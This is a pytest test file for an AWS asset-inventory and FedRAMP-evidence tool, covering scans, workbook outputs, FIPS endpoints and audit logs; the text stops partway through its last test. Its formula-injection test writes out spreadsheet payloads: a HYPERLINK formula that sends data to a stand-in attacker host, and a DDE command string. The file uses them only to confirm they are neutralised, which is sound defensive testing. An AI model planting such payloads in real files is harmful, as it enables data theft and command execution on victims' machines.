import json
import os
from pathlib import Path

import boto3
import pytest
from moto import mock_aws
from openpyxl import load_workbook

from cloudcensus.cli import iam_policy, main
from cloudcensus.registry import COLLECTORS, load_all, select
from cloudcensus.runner import run_scan
from cloudcensus.session import AwsContext

REGION = "us-east-1"


@pytest.fixture(autouse=True)
def ssm_gap_in_moto(monkeypatch):
    """moto does not implement ssm:DescribeInstanceInformation; while moto is active, answer it
    with 'no managed instances' so a simulated account scans Complete. (Stubber-based tests are
    unaffected: they run with moto inactive.) Error handling is tested separately."""
    from botocore.client import BaseClient
    from moto.core.models import botocore_stubber
    real = BaseClient._make_api_call

    def call(self, operation, params):
        if operation == "DescribeInstanceInformation" and botocore_stubber.enabled:
            return {"InstanceInformationList": []}
        if operation == "ListProtectedResources" and botocore_stubber.enabled:   # also not in moto
            return {"Results": []}
        return real(self, operation, params)
    monkeypatch.setattr(BaseClient, "_make_api_call", call)


@pytest.fixture(autouse=True)
def fake_creds(monkeypatch):
    for k, v in {"AWS_ACCESS_KEY_ID": "testing", "AWS_SECRET_ACCESS_KEY": "testing",
                 "AWS_SESSION_TOKEN": "testing", "AWS_DEFAULT_REGION": REGION}.items():
        monkeypatch.setenv(k, v)
    monkeypatch.delenv("AWS_PROFILE", raising=False)


def seed():
    ec2 = boto3.client("ec2", region_name=REGION)
    vpc = ec2.create_vpc(CidrBlock="10.10.0.0/16")["Vpc"]["VpcId"]
    sg = ec2.create_security_group(GroupName="web", Description="web", VpcId=vpc)["GroupId"]
    ec2.authorize_security_group_ingress(GroupId=sg, IpPermissions=[
        {"IpProtocol": "tcp", "FromPort": 22, "ToPort": 22, "IpRanges": [{"CidrIp": "0.0.0.0/0"}]}])
    ami = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    ec2.run_instances(ImageId=ami, MinCount=1, MaxCount=1, InstanceType="t3.micro",
                      TagSpecifications=[{"ResourceType": "instance", "Tags": [{"Key": "Name", "Value": "web1"}]}])
    boto3.client("s3", region_name=REGION).create_bucket(Bucket="cc-test-bucket")
    iam = boto3.client("iam")
    iam.create_user(UserName="alice")
    iam.create_access_key(UserName="alice")
    iam.create_policy(PolicyName="too-broad", PolicyDocument=json.dumps(
        {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}))
    iam.create_role(RoleName="app", AssumeRolePolicyDocument=json.dumps(
        {"Version": "2012-10-17", "Statement": [{"Effect": "Allow", "Principal": {"Service": "ec2.amazonaws.com"},
                                                 "Action": "sts:AssumeRole"}]}))
    boto3.client("kms", region_name=REGION).create_key(Description="app key")
    boto3.client("rds", region_name=REGION).create_db_instance(
        DBInstanceIdentifier="db1", DBInstanceClass="db.t3.micro", Engine="postgres",
        MasterUsername="u", MasterUserPassword="password123", AllocatedStorage=20)


@mock_aws
def test_full_scan_and_outputs(tmp_path):
    seed()
    aws = AwsContext()
    assert aws.partition == "aws" and not aws.fips
    res = run_scan(aws, select(["all"]), [REGION], workers=4, quiet=True)

    assert {r["Name"] for r in res.rows["ec2_instances"]} == {"web1"}
    open_rules = [r for r in res.rows["security_group_rules"] if r["OpenToWorld"]]
    assert any(r["Ports"] == "22" for r in open_rules)
    assert [b["Bucket"] for b in res.rows["s3_buckets"]] == ["cc-test-bucket"]
    alice = next(u for u in res.rows["iam_users"] if u["UserName"] == "alice")
    assert alice["ActiveAccessKeys"] == 1
    assert any(p["PolicyName"] == "too-broad" and p["GrantsFullAdmin"] for p in res.rows["iam_policies"])
    assert any(r["RoleName"] == "app" and "ec2.amazonaws.com" in r["TrustedPrincipals"]
               for r in res.rows["iam_roles"])
    assert len(res.rows["kms_keys"]) == 1
    assert res.rows["rds_instances"][0]["DBInstanceIdentifier"] == "db1"
    assert all(r["Account"] == aws.account for rows in res.rows.values() for r in rows)

    real_errors = [e for e in res.errors if e["Severity"] == "error"]
    print("errors:", real_errors)

    from cloudcensus.output import write_all
    paths = write_all(res, tmp_path, ["xlsx", "csv", "json"], "TEST")
    wb = load_workbook(paths[0])
    assert "Summary" in wb.sheetnames and "EC2 Instances" in wb.sheetnames
    assert wb["EC2 Instances"].max_row == 2
    assert (paths[1] / "EC2 Instances.csv").exists()
    assert json.loads(paths[2].read_text())["account"] == aws.account


@mock_aws
def test_cli_scan_subset(tmp_path, capsys, monkeypatch):
    import zipfile
    seed()
    result_file = tmp_path / "result.txt"
    monkeypatch.setenv("CLOUDCENSUS_RESULT_FILE", str(result_file))
    rc = main(["scan", "-r", REGION, "-s", "core,iam_users,security_group_rules", "-n", "Example",
               "-o", str(tmp_path / "out"), "-q", "--iiw"])
    assert rc == 0
    out = capsys.readouterr().out.strip().splitlines()
    assert len(out) == 1 and out[0].endswith("Example - AWS Reports - " + out[0].split(" - ")[-1])
    zpath = Path(out[0])
    assert zpath.suffix == ".zip" and result_file.read_text() == str(zpath)
    # only the zip is left behind - no loose files, no staging folder
    assert [p.name for p in (tmp_path / "out").iterdir()] == [zpath.name]
    names = zipfile.ZipFile(zpath).namelist()
    tops = {n.split("/")[0] for n in names}
    assert {"Asset Inventory", "Security Evidence"} <= tops <= {"Asset Inventory", "Security Evidence", "Scan Errors"}
    assert all("Scan Errors" in n for n in names if n.startswith("Scan Errors/"))
    assert any(n.startswith("Asset Inventory/") and n.endswith("Integrated Inventory Workbook.xlsx") for n in names)
    assert any(n.startswith("Asset Inventory/") and "CSV/" not in n and n.endswith(" - Dec 2026.xlsx") or
               n.startswith("Asset Inventory/") and n.endswith(".xlsx") for n in names)
    assert all("Security Evidence" in n for n in names if n.startswith("Security Evidence/"))
    assert not any("NIST" in n for n in names if n.startswith("Asset Inventory/"))
    with zipfile.ZipFile(zpath) as z:
        inv = next(n for n in names if n.startswith("Asset Inventory/") and n.endswith(".xlsx")
                   and "Integrated" not in n)
        z.extract(inv, tmp_path / "x")
    wb = load_workbook(tmp_path / "x" / inv)
    assert "IAM Users" in wb.sheetnames and "KMS Customer-Managed Keys" not in wb.sheetnames
    # a second run the same month never overwrites the first
    main(["scan", "-r", REGION, "-s", "vpcs", "-n", "Example", "-o", str(tmp_path / "out"), "-q"])
    second = Path(capsys.readouterr().out.strip())
    assert second.name.endswith(" (2).zip") and zpath.exists()


@mock_aws
def test_cli_no_zip_keeps_separate_files(tmp_path, capsys):
    rc = main(["scan", "-r", REGION, "-s", "vpcs", "-n", "Example", "-o", str(tmp_path), "-q", "--no-zip"])
    assert rc == 0
    outs = capsys.readouterr().out.strip().splitlines()
    assert outs[0].endswith(".xlsx") and os.path.exists(outs[0])
    assert not any("Integrated Inventory Workbook" in o for o in outs)   # IIW is opt-in since 0.4


def test_bad_args():
    assert main(["scan", "-s", "nope", "-q"]) == 2
    assert main(["scan", "-f", "pdf", "-q"]) == 2


def test_registry_and_policy():
    load_all()
    assert len(COLLECTORS) >= 20
    assert all(c.actions for c in COLLECTORS.values())
    pol = iam_policy(["all"])
    acts = pol["Statement"][0]["Action"]
    assert "ec2:DescribeInstances" in acts and not any(a.split(":")[1].startswith(("Put", "Delete", "Create"))
                                                       for a in acts)
    # never a way to read secret values or API keys
    every = [a for st in pol["Statement"] for a in st["Action"]]
    assert not any(a in every for a in ("secretsmanager:GetSecretValue", "ssm:GetParameter", "kms:Decrypt"))
    api = next(st for st in pol["Statement"] if "apigateway:GET" in st["Action"])
    assert api["Resource"] != "*" and all(r.endswith(("/restapis", "/apis")) for r in api["Resource"])


@mock_aws
def test_govcloud_partition_and_fips(monkeypatch):
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-gov-west-1")
    aws = AwsContext()
    # moto reports the partition from the region; FIPS should switch on automatically.
    assert aws.partition == "aws-us-gov"
    assert aws.fips is True
    assert aws.home_region == "us-gov-west-1"
    assert aws.client("ec2", "us-gov-west-1").meta.config.use_fips_endpoint is True
    # Every service uses FIPS in GovCloud - no exception list
    for svc in ("route53", "iam", "opensearch", "securityhub", "kms", "lambda"):
        assert aws.client(svc, "us-gov-west-1").meta.config.use_fips_endpoint is True, svc
    # Capture the real request host: S3 should go to the s3-fips endpoint.
    s3 = aws.client("s3", "us-gov-west-1")
    hosts = []
    s3.meta.events.register("before-send", lambda request, **_: hosts.append(request.url))
    s3.list_buckets()
    assert "s3-fips.us-gov-west-1" in hosts[0]
    assert set(aws.enabled_regions()) <= {"us-gov-west-1", "us-gov-east-1"}


@pytest.mark.parametrize("text,ver,expected", [
    ("Microsoft Windows Server 2016 Datacenter", "10.0.14393", "Windows Server 2016"),
    ("Microsoft Windows Server 2022 Datacenter", "10.0.20348", "Windows Server 2022"),
    ("Windows_Server-2012-R2_RTM-English-64Bit-Base-2023.01.11", "", "Windows Server 2012 R2"),
    ("Microsoft Windows", "10.0.17763", "Windows Server 2019"),
    ("Red Hat Enterprise Linux Server", "7.9", "RHEL 7"),
    ("Red Hat Enterprise Linux", "8.6", "RHEL 8"),
    ("RHEL-6.10_HVM-20190128-x86_64-0-Hourly2-GP2", "", "RHEL 6"),
    ("RHEL-9.4.0_HVM-20240605-x86_64-82-Hourly2-GP3", "", "RHEL 9"),
    ("Amazon Linux", "2", "Amazon Linux 2"),
    ("al2023-ami-2023.5.20240624.0-kernel-6.1-x86_64", "", "Amazon Linux 2023"),
    ("ubuntu/images/hvm-ssd/ubuntu-focal-20.04-amd64-server-20240531", "", "Ubuntu 20.04"),
    ("golden-image-app-v3", "", ""),
])
def test_os_normalize(text, ver, expected):
    from cloudcensus.osinfo import normalize
    assert normalize(text, ver)[0] == expected


@mock_aws
def test_ec2_os_detection_from_ami(tmp_path):
    ec2 = boto3.client("ec2", region_name=REGION)
    src = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    inst = ec2.run_instances(ImageId=src, MinCount=1, MaxCount=1)["Instances"][0]["InstanceId"]
    rhel = ec2.create_image(InstanceId=inst, Name="RHEL-7.9_HVM-20230809-x86_64-0-Hourly2-GP2")["ImageId"]
    win = ec2.create_image(InstanceId=inst, Name="Windows_Server-2016-English-Full-Base-2024.01.10")["ImageId"]
    ec2.run_instances(ImageId=rhel, MinCount=2, MaxCount=2)
    ec2.run_instances(ImageId=win, MinCount=1, MaxCount=1)
    res = run_scan(AwsContext(), select(["ec2_instances"]), [REGION], quiet=True)
    by_ami = {r["ImageId"]: r for r in res.rows["ec2_instances"]}
    assert by_ami[rhel]["OS"] == "RHEL 7" and by_ami[rhel]["OSVersion"] == "7.9"
    assert by_ami[rhel]["OSSupport"].startswith("End of maintenance")
    assert by_ami[win]["OS"] == "Windows Server 2016"
    assert by_ami[rhel]["OSSource"].startswith("AMI name")

    from cloudcensus.output import os_summary, write_all
    summ = {s["OS"]: s for s in os_summary(res)}
    assert summ["RHEL 7"]["Total"] == 2 and summ["Windows Server 2016"]["Running"] >= 1
    wb = load_workbook(write_all(res, tmp_path, ["xlsx"])[0])
    assert "OS Summary" in wb.sheetnames


def test_ssm_beats_ami():
    from cloudcensus.osinfo import classify
    row = classify({"PlatformDetails": "Windows"},
                   {"PlatformName": "Microsoft Windows Server 2022 Datacenter", "PlatformVersion": "10.0.20348",
                    "PingStatus": "Online"},
                   {"Name": "Windows_Server-2016-English-Full-Base-2020.01.01"})
    assert row["OS"] == "Windows Server 2022" and row["OSSource"] == "SSM agent" and row["SSMAgent"] == "Online"


@mock_aws
def test_report_title(tmp_path):
    from cloudcensus.output import write_xlsx
    res = run_scan(AwsContext(), select(["vpcs"]), [REGION], quiet=True)
    month = res.started.strftime("%b %Y")
    wb = load_workbook(write_xlsx(res, tmp_path / "a.xlsx", "TestSystem"))
    assert wb["Summary"]["A1"].value == f"TestSystem - AWS Asset Inventory - {month}"
    wb = load_workbook(write_xlsx(res, tmp_path / "b.xlsx", ""))
    assert wb["Summary"]["A1"].value == f"AWS Asset Inventory - {month}"


@mock_aws
def test_file_names_and_properties(tmp_path):
    import zipfile
    from cloudcensus.output import write_all
    res = run_scan(AwsContext(), select(["vpcs"]), [REGION], quiet=True)
    month = res.started.strftime("%b %Y")
    p1 = write_all(res, tmp_path, ["xlsx", "csv"], "example_system")
    assert p1[0].name == f"example_system - AWS Asset Inventory - {month}.xlsx"
    assert (p1[1] / "VPCs.csv").exists()
    p2 = write_all(res, tmp_path, ["xlsx"], "example_system")
    assert p2[0].name.endswith(f"{month} (2).xlsx")
    with zipfile.ZipFile(p1[0]) as z:
        blob = (z.read("docProps/core.xml") + z.read("docProps/app.xml")).decode().lower()
    assert "openpyxl" not in blob and "microsoft excel" not in blob and "cloudcensus" in blob
    custom = {p.name: p.value for p in load_workbook(p1[0]).custom_doc_props.props}
    assert custom["Scan status"] == "Complete" and custom["CloudCensus version"]
    wb = load_workbook(p1[0])
    assert wb.properties.creator == wb.properties.lastModifiedBy == res.arn.split("/")[-1]


@mock_aws
def test_errors_go_to_separate_workbook(tmp_path):
    from cloudcensus.output import write_all
    res = run_scan(AwsContext(), select(["vpcs", "ec2_instances"]), [REGION], quiet=True)
    res.errors.append({"Collector": "vpcs", "Region": REGION, "Severity": "error",
                       "Code": "AccessDenied", "Message": "not authorized to perform ec2:DescribeVpcs"})
    paths = write_all(res, tmp_path, ["xlsx", "csv", "json"], "TestSystem")
    report, csvdir, js, errs = paths
    assert errs.name.endswith(" - Scan Errors.xlsx")
    wb = load_workbook(report)
    assert "Errors" not in wb.sheetnames
    cells = [str(c.value) for row in wb["Summary"].iter_rows() for c in row if c.value is not None]
    # no error list in the inventory - only the one-line scan status pointing to the separate workbook
    mentions = [v for v in cells if "error" in v.lower()]
    assert mentions == ["Partial - some data could not be read (see the Scan Errors workbook)"]
    assert "AccessDenied" not in " ".join(cells)
    assert not any("rror" in f.name for f in csvdir.iterdir())
    assert "errors" not in json.loads(js.read_text())
    ews = load_workbook(errs)["Scan Errors"]
    vals = [c.value for row in ews.iter_rows() for c in row]
    assert "AccessDenied" in vals and "VPCs" in vals
    # No errors -> no errors workbook
    res.errors.clear()
    assert not any("Scan Errors" in p.name for p in write_all(res, tmp_path / "clean", ["xlsx"], "TestSystem"))


@mock_aws
def test_region_shortcuts():
    from cloudcensus.cli import resolve_regions
    aws = AwsContext()
    us = resolve_regions(aws, ["us"])
    assert us and all(r.startswith("us-") for r in us) and "us-east-1" in us and "us-west-2" in us
    assert not any(r.startswith(("eu-", "ap-", "ca-", "sa-")) for r in us)
    assert resolve_regions(aws, ["us", "eu-west-1"])[-1] == "eu-west-1"
    assert len(resolve_regions(aws, ["all"])) > len(us)
    assert resolve_regions(aws, ["us-east-1", "US-EAST-1"]) == ["us-east-1"]
    with pytest.raises(ValueError):
        resolve_regions(aws, ["us-gov-west-1"])  # wrong partition for commercial creds


@mock_aws
def test_region_shortcut_govcloud(monkeypatch):
    from cloudcensus.cli import resolve_regions
    monkeypatch.setenv("AWS_DEFAULT_REGION", "us-gov-west-1")
    assert set(resolve_regions(AwsContext(), ["us"])) == {"us-gov-west-1", "us-gov-east-1"}


@mock_aws
def test_menu_us_regions(tmp_path, monkeypatch, capsys):
    # profile, groups=1 (core), no per-type pick, regions choice 1 (US), format 1 (xlsx), outdir, name
    # then evidence=y, IIW=n, FIPS=n
    monkeypatch.delenv("CLOUDCENSUS_FIPS", raising=False)
    answers = iter(["", "1", "n", "1", "1", str(tmp_path), "TestSystem", "y", "n", "n"])
    monkeypatch.setattr("builtins.input", lambda *_: next(answers))
    import cloudcensus.cli as cli
    seen = {}
    real = cli.run_scan
    monkeypatch.setattr(cli, "run_scan", lambda aws, cols, regions, **kw: seen.setdefault("r", regions) and real(
        aws, cols[:1], regions[:1], **kw))
    assert main([]) == 0
    assert seen["r"] and all(r.startswith("us-") for r in seen["r"])


@mock_aws
def test_formula_injection_neutralised(tmp_path):
    """A tag like =HYPERLINK(...) must never become a live formula in the xlsx or CSV."""
    import zipfile
    from cloudcensus.output import write_all
    evil = '=HYPERLINK("http://evil.example/?d="&A1,"Click me")'
    ec2 = boto3.client("ec2", region_name=REGION)
    for val in (evil, "+cmd|' /C calc'!A0", "@SUM(1+1)", "-2+3"):
        ec2.create_vpc(CidrBlock="10.9.0.0/16",
                       TagSpecifications=[{"ResourceType": "vpc", "Tags": [{"Key": "Name", "Value": val}]}])
    res = run_scan(AwsContext(), select(["vpcs"]), [REGION], quiet=True)
    xlsx, csvdir = write_all(res, tmp_path, ["xlsx", "csv"], "=EVIL()")
    with zipfile.ZipFile(xlsx) as z:
        for name in z.namelist():
            if name.startswith("xl/worksheets/"):
                assert "<f>" not in z.read(name).decode(), name
    names = [c.value for row in load_workbook(xlsx)["VPCs"].iter_rows() for c in row]
    assert evil in names  # still shown, as plain text
    text = (csvdir / "VPCs.csv").read_text()
    assert "'=HYPERLINK" in text and "'+cmd" in text and "'@SUM" in text and "'-2+3" in text


def test_fips_endpoint_hosts_govcloud(monkeypatch):
    """Resolve real request hosts (no network): GovCloud must use FIPS hosts where they exist."""
    import botocore.session
    from botocore.config import Config
    monkeypatch.setenv("AWS_ACCESS_KEY_ID", "t")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "t")
    sess = botocore.session.get_session()
    expect = {"opensearch": "es-fips.us-gov-west-1", "securityhub": "securityhub-fips.us-gov-west-1",
              "kms": "kms-fips.us-gov-west-1", "lambda": "lambda-fips.us-gov-west-1",
              "s3": "s3-fips.us-gov-west-1"}
    ops = {"opensearch": "list_domain_names", "securityhub": "describe_hub", "kms": "list_keys",
           "lambda": "list_functions", "s3": "list_buckets"}

    class Stop(Exception):
        pass

    for svc, host in expect.items():
        c = sess.create_client(svc, region_name="us-gov-west-1", config=Config(use_fips_endpoint=True))
        seen = []

        def hook(request, **_):
            seen.append(request.url)
            raise Stop

        c.meta.events.register("before-send", hook)
        with pytest.raises(Stop):
            getattr(c, ops[svc])()
        assert host in seen[0], (svc, seen)


@mock_aws
def test_endpoints_are_recorded():
    aws = AwsContext()
    run_scan(aws, select(["vpcs"]), [REGION], quiet=True)
    assert any("ec2" in h for h in aws.endpoints) and any("sts" in h for h in aws.endpoints)


@mock_aws
def test_iiw_generated_and_template(tmp_path):
    from openpyxl import Workbook
    from cloudcensus.iiw import IIW_COLUMNS, write_iiw
    ec2 = boto3.client("ec2", region_name=REGION)
    ami = ec2.describe_images(Owners=["amazon"])["Images"][0]["ImageId"]
    ec2.run_instances(ImageId=ami, MinCount=1, MaxCount=1, TagSpecifications=[{
        "ResourceType": "instance", "Tags": [{"Key": "Name", "Value": "web"}, {"Key": "Owner", "Value": "Adam Z"},
                                             {"Key": "Function", "Value": "=CMD()"}]}])
    res = run_scan(AwsContext(), select(["ec2_instances"]), [REGION], quiet=True)

    gen = load_workbook(write_iiw(res, tmp_path / "gen.xlsx", "TestSystem"))["Inventory"]
    head = [c.value for c in gen[1]]
    assert head == IIW_COLUMNS
    row = dict(zip(head, [c.value for c in gen[2]]))
    assert row["UNIQUE ASSET IDENTIFIER"].startswith("i-") and row["Physical/Virtual"] == "Virtual"
    assert row["System Administrator/Owner"] == "Adam Z" and row["Asset Type"] == "AWS EC2 Instance"
    assert row["Function"] == "=CMD()" and gen.cell(row=2, column=head.index("Function") + 1).data_type == "s"

    # A template laid out like a newer official version: title rows, renamed/extra columns, a sample row
    t = Workbook()
    ws = t.active
    ws.title = "Inventory"
    ws["A1"] = "FedRAMP Integrated Inventory Workbook"
    hdr = ["UNIQUE ASSET IDENTIFIER", "IPv4 or IPv6\nAddress", "Virtual", "Public", "DNS Name or URL",
           "OS Name and Version", "Asset Type", "Diagram Label", "Serial #/Asset Tag#", "End-of-Life", "Notes"]
    for i, h in enumerate(hdr, 1):
        ws.cell(row=3, column=i, value=h)
    ws.cell(row=4, column=1, value="EXAMPLE-ROW")
    ws.cell(row=4, column=11, value="=1+1")  # template's own formula in an unmapped column must survive
    t.save(tmp_path / "template.xlsx")
    out = load_workbook(write_iiw(res, tmp_path / "filled.xlsx", "TestSystem", tmp_path / "template.xlsx"))["Inventory"]
    assert out["A1"].value == "FedRAMP Integrated Inventory Workbook"
    assert out["A4"].value.startswith("i-") and out["C4"].value == "Virtual" and out["G4"].value == "AWS EC2 Instance"
    assert out["I4"].value.startswith("i-")
    assert out["K4"].data_type == "f"


@mock_aws
def test_evidence_findings(tmp_path):
    from cloudcensus.evidence import run_checks, write_evidence
    seed()
    boto3.client("iam").create_login_profile(UserName="alice", Password="Passw0rd!Passw0rd!")
    res = run_scan(AwsContext(), select(["all"]), [REGION], quiet=True)
    findings, checked = run_checks(res)
    by = {(f.control, f.resource) for f in findings}
    assert ("IA-2(2)", "alice") in by                       # console user without MFA
    assert any(c == "SC-7" for c, _ in by)                   # SSH open to the world (seed)
    assert ("AC-6", "too-broad") in by                       # *:* policy
    assert any(c == "AU-2" for c, _ in by)                   # no CloudTrail
    assert checked["CM-8"] > 0
    wb = load_workbook(write_evidence(res, tmp_path / "ev.xlsx", "TestSystem"))
    assert wb.sheetnames[:2] == ["Control Summary", "Findings"] and wb.sheetnames[-1] == "Method"
    assert {"Security Group Rules", "CloudTrail Trails", "GuardDuty", "Security Hub"} <= set(wb.sheetnames)
    statuses = {r[0].value: r[2].value for r in wb["Control Summary"].iter_rows(min_row=5) if r[0].value}
    assert statuses["IA-2(2)"] == "Findings" and statuses["CM-8"] == "No findings"


@mock_aws
def test_audit_log(tmp_path):
    from cloudcensus.audit import append_audit_record
    from cloudcensus.output import write_all
    aws = AwsContext()
    res = run_scan(aws, select(["vpcs"]), [REGION], quiet=True)
    outs = write_all(res, tmp_path / "out", ["xlsx"], "TestSystem", iiw=True, evidence=True)
    log = tmp_path / "audit.log"
    append_audit_record(log, aws, res, outs, "TestSystem")
    append_audit_record(log, aws, res, outs, "TestSystem")
    lines = [json.loads(x) for x in log.read_text().splitlines()]
    assert len(lines) == 2 and oct(log.stat().st_mode)[-3:] == "600"
    rec = lines[0]
    assert rec["target"]["account"] == aws.account and rec["operator"]["caller_arn"] == aws.arn
    assert rec["crypto"]["endpoints_contacted"] and len(rec["outputs"]) == 3
    assert all(len(o["sha256"]) == 64 for o in rec["outputs"])


@mock_aws
def test_evidence_status_with_nothing_to_check(tmp_path):
    from cloudcensus.evidence import write_evidence
    res = run_scan(AwsContext(), select(["acm_certificates", "kms_keys"]), [REGION], quiet=True)
    wb = load_workbook(write_evidence(res, tmp_path / "ev.xlsx"))
    st = {r[0].value: r[2].value for r in wb["Control Summary"].iter_rows(min_row=5) if r[0].value}
    assert st["SC-17"] == "No applicable resources found" and st["SC-12"] == "No applicable resources found"
    assert st["AC-6"].startswith("Not assessed")


@mock_aws
def test_security_sheets_only_in_security_workbook(tmp_path):
    from cloudcensus.output import SECURITY_SHEETS, write_all
    seed()
    res = run_scan(AwsContext(), select(["all"]), [REGION], quiet=True)
    titles = {c.key: c.title for c in res.collectors}
    sec_titles = {titles[k] for k in SECURITY_SHEETS}
    paths = write_all(res, tmp_path, ["xlsx", "csv", "json"], "TestSystem", iiw=True, evidence=True)
    inv_xlsx, inv_csv, inv_json, iiw_x, sec_x = paths[:5]
    inv = load_workbook(inv_xlsx)
    assert not sec_titles & set(inv.sheetnames)
    summary_text = " ".join(str(c.value) for row in inv["Summary"].iter_rows() for c in row if c.value)
    assert not any(t in summary_text for t in sec_titles)
    assert not any(f.stem in sec_titles for f in inv_csv.iterdir())
    assert not set(SECURITY_SHEETS) & set(json.loads(inv_json.read_text())["resources"])
    sec = load_workbook(sec_x)
    assert sec_titles <= set(sec.sheetnames)
    sg = sec["Security Group Rules"]
    assert sg.max_row > 1 and "OpenToWorld" in [c.value for c in sg[1]]

    # --no-evidence: security data is still delivered (without the control analysis), never dropped
    p2 = write_all(res, tmp_path / "noev", ["xlsx"], "TestSystem", evidence=False)
    sec2 = load_workbook([p for p in p2 if "Security Evidence" in p.name][0])
    assert "Control Summary" not in sec2.sheetnames and sec_titles <= set(sec2.sheetnames)


def _stubbed_ctx(responses):
    """A collector context whose clients replay canned AWS responses (SSM APIs aren't in moto)."""
    import datetime as dt
    import botocore.session
    from botocore.stub import Stubber
    sess = botocore.session.get_session()
    clients = {}
    stubbers = _stubbed_ctx.stubbers = []
    for svc, calls in responses.items():
        c = sess.create_client(svc, region_name=REGION, aws_access_key_id="t", aws_secret_access_key="t")
        st = Stubber(c)
        for call in calls:
            op, resp = call[0], call[1]
            expected = call[2] if len(call) > 2 else None
            st.add_response(op, resp, expected) if expected is not None else st.add_response(op, resp)
        st.activate()
        stubbers.append(st)
        clients[svc] = c

    from cloudcensus.session import RegionContext

    class Ctx:
        region = REGION
        account = "123456789012"
        partition = "aws"
        note = RegionContext.note
        try_call = RegionContext.try_call

        def __init__(self):
            self.problems = []

        def client(self, service, region=None):
            return clients[service]
    return Ctx()


EC2_NAMES = ("describe_instances", {"Reservations": [{"Instances": [
    {"InstanceId": "i-aaa", "Tags": [{"Key": "Name", "Value": "web1"}]},
    {"InstanceId": "i-bbb", "Tags": [{"Key": "Name", "Value": "db1"}]},
    {"InstanceId": "i-ccc", "Tags": [{"Key": "Name", "Value": "app1"}]}]}]})


def _software_and_patch_rows():
    import datetime as dt
    from cloudcensus.collectors.software import patch_compliance, software_inventory
    app = lambda n, v, p="Red Hat, Inc.": {"Name": n, "Version": v, "Publisher": p, "Architecture": "x86_64"}
    entries = lambda iid, items, token=None: {
        "TypeName": "AWS:Application", "InstanceId": iid, "SchemaVersion": "1.1",
        "CaptureTime": "2026-12-10T00:00:00Z", "Entries": items, **({"NextToken": token} if token else {})}
    req = lambda iid, token=None: {"InstanceId": iid, "TypeName": "AWS:Application", "MaxResults": 50,
                                   **({"NextToken": token} if token else {})}
    sw_ctx = _stubbed_ctx({
        "ssm": [("describe_instance_information", {"InstanceInformationList": [
                    {"InstanceId": "i-aaa"}, {"InstanceId": "i-bbb"}, {"InstanceId": "i-ccc"}]}, None),
                # i-aaa spans two pages: the second must be requested with the NextToken
                ("list_inventory_entries", entries("i-aaa", [app("openssl", "3.0.7")], "page2"), req("i-aaa")),
                ("list_inventory_entries", entries("i-aaa", [app("nginx", "1.24.0")]), req("i-aaa", "page2")),
                ("list_inventory_entries", entries("i-bbb", [app("openssl", "3.0.7"), app("=HYPERLINK(1)", "1")]),
                 req("i-bbb")),
                ("list_inventory_entries", entries("i-ccc", []), req("i-ccc"))],
        "ec2": [EC2_NAMES]})
    now = dt.datetime.now(dt.timezone.utc)
    pc_ctx = _stubbed_ctx({
        "ssm": [("describe_instance_information", {"InstanceInformationList": [
                    {"InstanceId": "i-aaa"}, {"InstanceId": "i-bbb"}, {"InstanceId": "i-ccc"}]}),
                ("describe_instance_patch_states", {"InstancePatchStates": [
                    {"InstanceId": "i-aaa", "PatchGroup": "default", "BaselineId": "pb-0123456789abcdef0", "OperationStartTime": now,
                     "OperationEndTime": now, "Operation": "Scan", "MissingCount": 0, "FailedCount": 0,
                     "InstalledCount": 120},
                    {"InstanceId": "i-bbb", "PatchGroup": "default", "BaselineId": "pb-0123456789abcdef0", "OperationStartTime": now,
                     "OperationEndTime": now, "Operation": "Install", "MissingCount": 5, "FailedCount": 1,
                     "CriticalNonCompliantCount": 2, "SecurityNonCompliantCount": 1, "InstalledCount": 80}]})],
        "ec2": [EC2_NAMES]})
    tag = lambda rows: [{"Account": "123456789012", "Region": REGION, **r} for r in rows]
    sw = tag(software_inventory(sw_ctx))
    pc = tag(patch_compliance(pc_ctx))
    return sw, pc


def test_software_and_patch_collectors():
    sw, pc = _software_and_patch_rows()
    assert len(sw) == 4 and {r["InstanceName"] for r in sw} == {"web1", "db1"}
    assert {r["Software"] for r in sw if r["InstanceId"] == "i-aaa"} == {"openssl", "nginx"}  # both pages
    assert {(r["Software"], r["Version"]) for r in sw} >= {("openssl", "3.0.7"), ("nginx", "1.24.0")}
    by = {r["InstanceId"]: r for r in pc}
    assert by["i-aaa"]["PatchStatus"] == "Compliant"
    assert by["i-bbb"]["PatchStatus"] == "Non-compliant" and by["i-bbb"]["MissingCount"] == 5
    assert by["i-ccc"]["PatchStatus"] == "Never scanned by Patch Manager"


def test_software_and_patch_outputs(tmp_path):
    import datetime as dt
    from cloudcensus.evidence import run_checks
    from cloudcensus.output import write_all
    from cloudcensus.registry import select as sel
    from cloudcensus.runner import ScanResult
    sw, pc = _software_and_patch_rows()
    ec2 = [{"Account": "123456789012", "Region": REGION, "InstanceId": i, "Name": n, "State": "running",
            "OS": "RHEL 8", "OSVersion": "8.6", "InstanceType": "t3.micro", "IMDSv2Required": True}
           for i, n in (("i-aaa", "web1"), ("i-bbb", "db1"), ("i-ccc", "app1"), ("i-ddd", "nossm"))]
    res = ScanResult("123456789012", "aws", "arn:aws:iam::123456789012:user/jdoe", [REGION],
                     started=dt.datetime.now(dt.timezone.utc), finished=dt.datetime.now(dt.timezone.utc),
                     rows={"ec2_instances": ec2, "software_inventory": sw, "patch_compliance": pc},
                     collectors=sel(["ec2_instances", "software_inventory", "patch_compliance"]))
    inv_x, inv_csv, iiw_x, sec_x = write_all(res, tmp_path, ["xlsx", "csv"], "TestSystem", iiw=True, evidence=True)

    inv = load_workbook(inv_x)
    assert {"Software Summary", "Software Inventory"} <= set(inv.sheetnames)
    assert "Patch Compliance" not in inv.sheetnames
    summ = [[c.value for c in r] for r in inv["Software Summary"].iter_rows()]
    openssl = next(r for r in summ if r[0] == "openssl")
    assert openssl[3] == 2  # on two instances
    assert inv["Software Inventory"].cell(row=1, column=1).value == "Account"
    assert all(c.data_type != "f" for row in inv["Software Inventory"].iter_rows() for c in row)
    ec2_hdr = [c.value for c in inv["EC2 Instances"][1]]
    col = ec2_hdr.index("InstalledSoftware")
    vals = {r[ec2_hdr.index("InstanceId")].value: r[col].value for r in inv["EC2 Instances"].iter_rows(min_row=2)}
    assert vals["i-aaa"] == "2 packages" and vals["i-ddd"].startswith("Not collected")
    summary_text = " ".join(str(c.value) for r in inv["Summary"].iter_rows() for c in r if c.value)
